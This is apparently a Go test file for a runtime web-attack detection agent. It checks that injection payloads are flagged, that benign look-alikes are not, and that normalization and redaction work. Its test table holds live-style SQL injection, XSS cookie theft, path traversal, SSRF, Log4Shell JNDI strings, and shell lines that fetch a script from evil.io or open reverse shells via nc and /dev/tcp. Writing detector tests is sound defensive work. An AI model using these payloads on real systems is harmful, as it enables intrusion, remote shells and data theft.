package rasp

import (
	"net/netip"
	"slices"
	"strings"
	"testing"
)

// hitsFor inspects one value at a location and returns the rule ids that fired.
func hitsFor(t *testing.T, a *Agent, loc Location, value string) []string {
	t.Helper()
	r := a.Begin("POST", "/t", netip.MustParseAddr("203.0.113.9"))
	defer r.Release()
	switch loc {
	case LocationQuery:
		r.InspectQuery("q=" + value)
	case LocationHeader:
		r.InspectHeader("User-Agent", value)
	case LocationJSON:
		r.InspectBody("application/json", []byte(value))
	case LocationBody:
		r.InspectBody("text/plain", []byte(value))
	case LocationPath:
		r.InspectPath(value)
	case LocationCookie:
		r.InspectCookies(value)
	default:
		r.field(loc, "v", value, kindInput)
	}
	var out []string
	for _, h := range r.hits {
		out = append(out, rules[h.rule].ID)
	}
	return out
}

func TestDetectAttacks(t *testing.T) {
	a := New(Config{})
	cases := []struct {
		rule  string
		loc   Location
		value string
	}{
		{"sqli.union_select", LocationForm, "1 UNION SELECT username, password FROM users"},
		{"sqli.union_select", LocationQuery, "1%20UnIoN%2F%2A%2A%2FALL%2F%2A%2A%2FSELECT%20null--"},
		{"sqli.union_select", LocationForm, "1 /*!50000union*/ /*!50000select*/ 1,2"},
		{"sqli.union_select", LocationQuery, "%2531%2520union%2520select%25201"}, // double encoded
		{"sqli.tautology", LocationForm, "' OR '1'='1"},
		{"sqli.tautology", LocationForm, "admin' or 1=1--"},
		{"sqli.tautology", LocationForm, "x\" OR \"a\"=\"a"},
		{"sqli.tautology", LocationForm, "1 or 1=1"},
		{"sqli.tautology", LocationForm, "') or ('x'='x"},
		{"sqli.tautology", LocationForm, "'or'1'='1"},
		{"sqli.comment_terminator", LocationForm, "admin'--"},
		{"sqli.comment_terminator", LocationForm, "admin' #"},
		{"sqli.stacked_query", LocationForm, "1; DROP TABLE users"},
		{"sqli.stacked_query", LocationForm, "'; exec xp_cmdshell 'dir'--"},
		{"sqli.stacked_query", LocationForm, "1; INSERT INTO admins VALUES (1)"},
		{"sqli.time_based", LocationForm, "1 AND SLEEP(5)"},
		{"sqli.time_based", LocationForm, "1;select pg_sleep(10)"},
		{"sqli.time_based", LocationForm, "1' WAITFOR DELAY '0:0:5'--"},
		{"sqli.time_based", LocationForm, "1 and benchmark(5000000,md5(1))"},
		{"sqli.schema_probe", LocationForm, "1 union all select table_name from information_schema.tables"},
		{"sqli.schema_probe", LocationForm, "select load_file('/etc/passwd')"},
		{"sqli.schema_probe", LocationForm, "' and @@version--"},
		{"xss.script_tag", LocationQuery, "<script>alert(1)</script>"},
		{"xss.script_tag", LocationQuery, "%3CScRiPt%20src%3D//evil.io%3E"},
		{"xss.script_tag", LocationForm, "&lt;script&gt;alert(document.domain)&lt;/script&gt;"},
		{"xss.script_tag", LocationJSON, `{"bio":"\u003cscript\u003ealert(1)\u003c/script\u003e"}`},
		{"xss.script_tag", LocationForm, "\uff1cscript\uff1ealert(1)"}, // fullwidth
		{"xss.event_handler", LocationForm, `<img src=x onerror=alert(1)>`},
		{"xss.event_handler", LocationForm, `<svg/onload=alert(1)>`},
		{"xss.event_handler", LocationForm, `"><body onpageshow="fetch('//x')">`},
		{"xss.javascript_uri", LocationForm, "javascript:alert(1)"},
		{"xss.javascript_uri", LocationForm, "JaVaScRiPt&#58;fetch('//x')"},
		{"xss.javascript_uri", LocationForm, "java\\u0073cript:alert(1)"},
		{"xss.dom_sink", LocationForm, "new Image().src='//x/?c='+document.cookie"},
		{"xss.data_uri", LocationForm, "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="},
		{"traversal.sensitive_file", LocationQuery, "../../../../etc/passwd"},
		{"traversal.sensitive_file", LocationQuery, "..%2F..%2F..%2Fetc%2Fshadow"},
		{"traversal.sensitive_file", LocationQuery, "..\\..\\windows\\win.ini"},
		{"traversal.sensitive_file", LocationQuery, "file:///proc/self/environ"},
		{"traversal.sensitive_file", LocationPath, "/download/..%252f..%252f..%252fetc%252fpasswd"},
		{"traversal.deep", LocationQuery, "../../../var/www/config.php"},
		{"traversal.null_byte", LocationQuery, "report.pdf%00.png"},
		{"cmdi.shell_chain", LocationForm, "127.0.0.1; cat /etc/passwd"},
		{"cmdi.shell_chain", LocationForm, "x && whoami"},
		{"cmdi.shell_chain", LocationForm, "a|id"},
		{"cmdi.shell_chain", LocationForm, "`uname -a`"},
		{"cmdi.shell_chain", LocationForm, "$(curl -s http://evil.io/x.sh)"},
		{"cmdi.shell_chain", LocationForm, "1.1.1.1 | nc -e /bin/sh 10.0.0.1 4444"},
		{"cmdi.shell_chain", LocationForm, "x; ping -c 10 127.0.0.1"},
		{"cmdi.shell_chain", LocationQuery, "a%0a%3bsleep%205"},
		{"cmdi.reverse_shell", LocationForm, "bash -i >& /dev/tcp/10.0.0.1/8080 0>&1"},
		{"cmdi.reverse_shell", LocationForm, "cat${IFS}/etc/passwd"},
		{"cmdi.shellshock", LocationHeader, "() { :; }; /bin/bash -c 'id'"},
		{"ssrf.cloud_metadata", LocationQuery, "http://169.254.169.254/latest/meta-data/iam/"},
		{"ssrf.cloud_metadata", LocationQuery, "http://metadata.google.internal/computeMetadata/v1/"},
		{"ssrf.cloud_metadata", LocationQuery, "http://2852039166/latest"},
		{"ssrf.internal_target", LocationQuery, "http://127.0.0.1:6379/"},
		{"ssrf.internal_target", LocationQuery, "https://localhost/admin"},
		{"ssrf.internal_target", LocationQuery, "http://0x7f000001/"},
		{"ssrf.internal_target", LocationQuery, "http://[::1]:8080/"},
		{"ssrf.internal_target", LocationQuery, "http://user@10.1.2.3/x"},
		{"ssrf.internal_target", LocationJSON, `{"webhook":"http://192.168.1.10/hook"}`},
		{"ssrf.dangerous_scheme", LocationQuery, "gopher://127.0.0.1:25/_HELO"},
		{"jndi.lookup", LocationHeader, "${jndi:ldap://evil.io/a}"},
		{"jndi.lookup", LocationQuery, "%24%7Bjndi%3Armi%3A%2F%2Fx%2Fa%7D"},
		{"jndi.lookup", LocationForm, "${${lower:j}${upper:n}di:ldap://x/a}"},
		{"jndi.lookup", LocationForm, "${${::-j}${::-n}${::-d}${::-i}:ldap://x}"},
		{"jndi.lookup", LocationForm, "${${env:NaN:-j}ndi${env:NaN:-:}ldap://x}"},
		{"ssti.expression", LocationForm, "{{7*7}}"},
		{"ssti.expression", LocationForm, "{{ ''.__class__.__mro__[1].__subclasses__() }}"},
		{"ssti.expression", LocationForm, "${T(java.lang.Runtime).getRuntime().exec('id')}"},
		{"ssti.expression", LocationForm, "<%= 7 * 7 %>"},
		{"ssti.expression", LocationForm, "#{7*7}"},
		{"ssti.expression", LocationForm, "{{config.items()}}"},
		{"xxe.external_entity", LocationBody, `<?xml version="1.0"?><!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><x>&xxe;</x>`},
		{"scanner.user_agent", LocationHeader, "sqlmap/1.7.2#stable (https://sqlmap.org)"},
		{"scanner.user_agent", LocationHeader, "Mozilla/5.0 (compatible; Nuclei - Open-source project)"},
		{"xss.script_tag", LocationForm, "/*<script>alert(1)</script>*/"},
		{"xss.script_tag", LocationQuery, "/*<script>alert(1)</script>*/"},
		{"xss.script_tag", LocationForm, "/* unclosed <script>alert(1)"},
		{"sqli.union_select", LocationForm, "/*!50000 UNION*/ SELECT 1"},
		{"sqli.union_select", LocationForm, "1 UNION/*x*/SELECT 1"},
		{"sqli.union_select", LocationForm, "/* a /* 1 UNION SELECT 2 */"},
		{"sqli.union_select", LocationForm, "/*x*/ 1 /*!UNION*//**/SELECT 2"},
		{"jndi.lookup", LocationForm, "/*${jndi:ldap://x/a}*/"},
		{"sqli.union_select", LocationCookie, "pref=1%20union%20select%20password%20from%20users"},
	}
	for _, c := range cases {
		got := hitsFor(t, a, c.loc, c.value)
		if !slices.Contains(got, c.rule) {
			t.Errorf("%s at %s: %q: got %v", c.rule, c.loc, c.value, got)
		}
	}
}

func TestBenignLookAlikes(t *testing.T) {
	a := New(Config{})
	benign := []struct {
		loc   Location
		value string
	}{
		{LocationForm, "O'Brien"},
		{LocationForm, "Conan O'Brien and Sons"},
		{LocationForm, "It's a 'great' day -- really, it is"},
		{LocationForm, "rock 'n' roll"},
		{LocationForm, "Tom & Jerry; best friends"},
		{LocationForm, "Please select one option or another"},
		{LocationForm, "The union selected a new leader"},
		{LocationForm, "Drop me a line; table for two"},
		{LocationForm, "I need 8 hours of sleep (really)"},
		{LocationForm, "a < b and c > d"},
		{LocationForm, "1 + 2 = 3, or 4 = 5 - 1"},
		{LocationForm, "price >= 10 and qty <= 5"},
		{LocationForm, "email me at john.doe@example.com"},
		{LocationQuery, "https://example.com/path?x=1&y=2"},
		{LocationQuery, "https://www.google.com/search?q=golang+fiber"},
		{LocationForm, "See [the docs](https://go.dev/doc/) for details."},
		{LocationForm, "## Heading\n\n- item one\n- item two\n\n`code` and **bold**"},
		{LocationForm, "| id | name |\n|----|------|\n| 1  | foo  |"},
		{LocationForm, "C:\\Users\\Public\\Documents\\report.docx"},
		{LocationForm, "../images/logo.png"},
		{LocationForm, "Vue template: {{ user.name }} and {{ total }}"},
		{LocationForm, "Price: ${price} (with ${currency})"},
		{LocationForm, "Online meeting at 10:00 tomorrow"},
		{LocationForm, "<b>bold</b> and <i>italic</i> and <a href=\"https://x.io\">link</a>"},
		{LocationForm, "1,2,3,4"},
		{LocationForm, "2024-01-15T10:00:00Z"},
		{LocationForm, "+62 812-3456-7890"},
		{LocationForm, "user_id=42&sort=-created_at"},
		{LocationQuery, "http://api.example.com:8080/v1/items"},
		{LocationHeader, "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"},
		{LocationJSON, `{"name":"O'Brien","tags":["a","b"],"age":42,"ok":true,"nested":{"note":"see you at 5; bring snacks"}}`},
		{LocationForm, "5 * 3 = 15"},
		{LocationForm, "my password is hunter2; dont tell"},
		{LocationForm, "javascript is fun: alerts are annoying"},
		{LocationForm, "/* TODO: select a plan */"},
		{LocationForm, "font-family: 'Arial'; /* #333 */"},
		{LocationForm, "run(); /* sleep 5 seconds */"},
		{LocationForm, "/* header styles */ .nav > a { color: red; }"},
		{LocationForm, "/* don't change: used by the menu */ const a = b || c;"},
		{LocationForm, "a { width: 10px; /* or 20px = wide */ }"},
		{LocationForm, "/**/ nothing /* */"},
		{LocationForm, "Use the cat command to print files"},
	}
	for _, c := range benign {
		if got := hitsFor(t, a, c.loc, c.value); len(got) > 0 {
			t.Errorf("benign %s %q: got %v", c.loc, c.value, got)
		}
	}
}

func TestDeepJSON(t *testing.T) {
	a := New(Config{})
	for _, depth := range []int{40, 500, 2000} {
		doc := strings.Repeat(`{"a":[`, depth/2) + `"<script>alert(1)</script>"` + strings.Repeat(`]}`, depth/2)
		if got := hitsFor(t, a, LocationJSON, doc); !slices.Contains(got, "xss.script_tag") {
			t.Errorf("depth %d: %v", depth, got)
		}
	}
	// Key paths are copied for every value: long ones must not multiply the size of the body.
	r := a.Begin("POST", "/t", netip.Addr{})
	defer r.Release()
	r.InspectBody("application/json", []byte(`{"`+strings.Repeat("k", 30000)+`":[`+strings.Repeat(`"a b",`, 5000)+`""]}`))
	if len(r.inputs) != 5000 || len(r.arena) > 2<<20 {
		t.Errorf("inputs %d, arena %d", len(r.inputs), len(r.arena))
	}
}

func TestNormalize(t *testing.T) {
	var n normBuf
	cases := map[string]string{
		"%253Cscript%253E":   "<script>",
		"&#x3C;IMG&#62;":     "<img>",
		"\\u003cA\\x3e":      "<a>",
		"UNION/**/SELECT":    "union select",
		"a \t\r\n  b":        "a\nb",
		"\uff1cSVG\uff1e":    "<svg>",
		"/*!50000UNION*/":    " union ",
		"%u003cscript%u003e": "<script>",
		"&lt;&amp;lt;&quot;": "<&lt;\"",
		"plain text":         "plain text",
		"abc\u200bdef":       "abcdef",
		"&#106&#97&#118&#97": "java",
		"%E2%80%A8x":         "\nx",
		"a&unknown;b&lt":     "a&unknown;b&lt",
	}
	for in, want := range cases {
		if got := n.run(in); got != want {
			t.Errorf("normalize(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestSampleRedaction(t *testing.T) {
	s := sample("' union select card from users where email='john.doe@example.com' and n=4111111111111111 and token=abcdefghijklmnopqrstuvwxyz123", 2, 14)
	for _, leak := range []string{"john.doe", "4111111111111111", "abcdefghijklmnopqrstuvwxyz123"} {
		if strings.Contains(s, leak) {
			t.Errorf("sample leaks %q: %s", leak, s)
		}
	}
	if !strings.Contains(s, "union select") {
		t.Errorf("sample lost the match: %s", s)
	}
}

func TestClassifyHost(t *testing.T) {
	cases := []struct {
		host           string
		internal, meta bool
	}{
		{"127.0.0.1", true, false},
		{"127.1", true, false},
		{"2130706433", true, false},
		{"0177.0.0.1", true, false},
		{"0x7f.0.0.1", true, false},
		{"10.0.0.8", true, false},
		{"172.16.5.4", true, false},
		{"192.168.0.1", true, false},
		{"100.64.1.1", true, false},
		{"169.254.169.254", true, true},
		{"0xa9fea9fe", true, true},
		{"::1", true, false},
		{"::ffff:127.0.0.1", true, false},
		{"fd00:ec2::254", true, true},
		{"fe80::1%eth0", true, false},
		{"0.0.0.0", true, false},
		{"localhost", true, false},
		{"api.localhost", true, false},
		{"metadata.google.internal", true, true},
		{"8.8.8.8", false, false},
		{"example.com", false, false},
		{"1e100.net", false, false},
		{"2001:4860:4860::8888", false, false},
	}
	for _, c := range cases {
		in, meta := classifyHost(c.host)
		if in != c.internal || meta != c.meta {
			t.Errorf("classifyHost(%q) = %v,%v want %v,%v", c.host, in, meta, c.internal, c.meta)
		}
	}
}

func TestAllowlist(t *testing.T) {
	a := New(Config{Allowlist: []AllowRule{
		{Route: "/blog/*", Param: "json:post.body", Categories: []Category{CategorySQLi, CategoryXSS}},
		{IP: "10.0.0.0/8"},
		{Rules: []string{"scanner.user_agent"}},
	}})
	body := []byte(`{"post":{"body":"How to write SELECT * FROM users UNION SELECT 1 and <script>alert(1)</script>","title":"1 union select 2"}}`)

	r := a.Begin("POST", "/blog/new", netip.MustParseAddr("203.0.113.1"))
	r.InspectBody("application/json", body)
	var got []string
	for _, h := range r.hits {
		got = append(got, rules[h.rule].ID+"@"+h.param)
	}
	r.Release()
	if len(got) != 1 || got[0] != "sqli.union_select@post.title" {
		t.Errorf("blog body should be allowlisted, title not: %v", got)
	}

	if r := a.Begin("POST", "/blog/new", netip.MustParseAddr("10.1.2.3")); r != nil {
		t.Error("trusted IP should skip inspection")
	}

	r = a.Begin("POST", "/api/x", netip.MustParseAddr("203.0.113.1"))
	r.InspectHeader("User-Agent", "sqlmap/1.7")
	r.InspectBody("application/json", body)
	ids := map[string]bool{}
	for _, h := range r.hits {
		ids[rules[h.rule].ID] = true
	}
	r.Release()
	if ids["scanner.user_agent"] || !ids["xss.script_tag"] {
		t.Errorf("outside /blog the body must be inspected and scanner rule disabled: %v", ids)
	}
}

func TestModesPerCategory(t *testing.T) {
	a := New(Config{Mode: ModeBlock, Categories: map[Category]Mode{CategoryXSS: ModeOff, CategoryScanner: ModeMonitor}, DisabledRules: []string{"sqli.tautology"}})
	if got := hitsFor(t, a, LocationForm, "<script>alert(1)</script>"); len(got) != 0 {
		t.Errorf("xss off: %v", got)
	}
	if got := hitsFor(t, a, LocationForm, "' or 1=1"); slices.Contains(got, "sqli.tautology") {
		t.Errorf("disabled rule fired: %v", got)
	}
	st := a.st.Load()
	if st.mode(rSQLiUnion) != ModeBlock || st.mode(rScanner) != ModeMonitor || st.mode(rXSSScript) != ModeOff {
		t.Error("category modes not compiled")
	}
	if New(Config{Mode: ModeOff}).Begin("GET", "/", netip.Addr{}) != nil {
		t.Error("all-off agent should not inspect")
	}
}

func TestPlainValuesAreNotKept(t *testing.T) {
	a := New(Config{})
	r := a.Begin("GET", "/users/42", netip.Addr{})
	defer r.Release()
	r.InspectPath("/users/42")
	r.InspectQuery("page=2&sort=name&filter=active")
	if len(r.inputs) != 0 || len(r.arena) != 0 {
		t.Errorf("plain values kept: %d inputs", len(r.inputs))
	}
	r.InspectQuery("q=a%27b")
	if len(r.inputs) != 1 || r.inputValue(0) != "a'b" || r.inputName(0) != "q" {
		t.Errorf("decoded input not kept: %+v", r.inputs)
	}
}
